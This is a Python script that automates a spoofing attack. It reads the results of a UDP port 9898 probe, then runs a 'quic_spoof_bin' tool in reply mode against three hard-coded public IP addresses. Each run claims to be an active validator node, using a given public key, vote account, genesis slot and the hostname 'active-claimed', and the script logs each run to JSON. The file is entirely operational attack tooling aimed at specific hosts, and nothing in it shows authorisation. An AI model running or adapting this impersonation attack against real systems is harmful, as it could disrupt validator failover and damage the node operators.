#!/usr/bin/env python3
"""Run quic_spoof_bin (mode=reply) against every host that answered the 9898 probe."""
import json, os, subprocess, sys, time

ORDER = ["86.105.224.20", "155.254.22.14", "45.154.33.71"]
HERE = os.path.dirname(os.path.abspath(__file__))

def main():
    res = json.load(open("probe_r41_result.json"))
    replied = {}
    for rr in res.get("quic9898_rounds", []):
        for k, v in (rr.get("results") or {}).items():
            if v.get("packets"):
                host, kind = k.split("|", 1)
                replied.setdefault(host, set()).add(kind)
    summary = {"replied_hosts": {h: sorted(v) for h, v in replied.items()}, "runs": {}}
    print("# 9898 replied hosts:", summary["replied_hosts"], flush=True)
    if not replied:
        summary["note"] = "no host answered UDP 9898 in any round; quic_spoof not invoked"
        json.dump(summary, open("spoof_result.json", "w"), indent=1)
        return
    for host in ORDER:
        if host not in replied:
            continue
        out_json = f"spoof_{host}.json"
        cmd = [os.path.join(HERE, "quic_spoof_bin"),
               "--addr", f"{host}:9898",
               "--active-ip", "155.254.22.14",
               "--active-pubkey", "FwnWx7x99rGwLmipzz8ii15NqcHkKRo2oS1Y7j6LivgZ",
               "--genesis-slot", "459652999",
               "--version", "0.2.0-pl.3",
               "--rollback=false",
               "--family", "agave",
               "--vote-account", "9f7dqiYNBZbgPesAnLeWnKCtxYHSfMg5x1EMZCJwVwG7",
               "--hostname", "active-claimed",
               "--mode", "reply",
               "--timeout", "25s",
               "--json-out", out_json]
        t0 = time.time()
        try:
            p = subprocess.run(cmd, capture_output=True, text=True, timeout=45)
            rc, so, se = p.returncode, p.stdout, p.stderr
        except Exception as e:
            rc, so, se = -1, "", repr(e)
        rec = {"rc": rc, "dt": round(time.time() - t0, 3), "stdout": so[-20000:], "stderr": se[-4000:]}
        if os.path.exists(out_json):
            try:
                rec["parsed"] = json.load(open(out_json))
            except Exception as e:
                rec["parsed_err"] = repr(e)
        summary["runs"][host] = rec
        print(f"# spoof {host} rc={rc} dt={rec['dt']}", flush=True)
        print(so[-4000:], flush=True)
        time.sleep(2)
    json.dump(summary, open("spoof_result.json", "w"), indent=1)
    print("R41_SPOOF_SUMMARY_BEGIN")
    print(json.dumps(summary["replied_hosts"]))
    print(json.dumps({h: {k: v for k, v in r.items() if k in ("rc", "dt", "parsed")} for h, r in summary["runs"].items()}, indent=1))
    print("R41_SPOOF_SUMMARY_END")

if __name__ == "__main__":
    main()
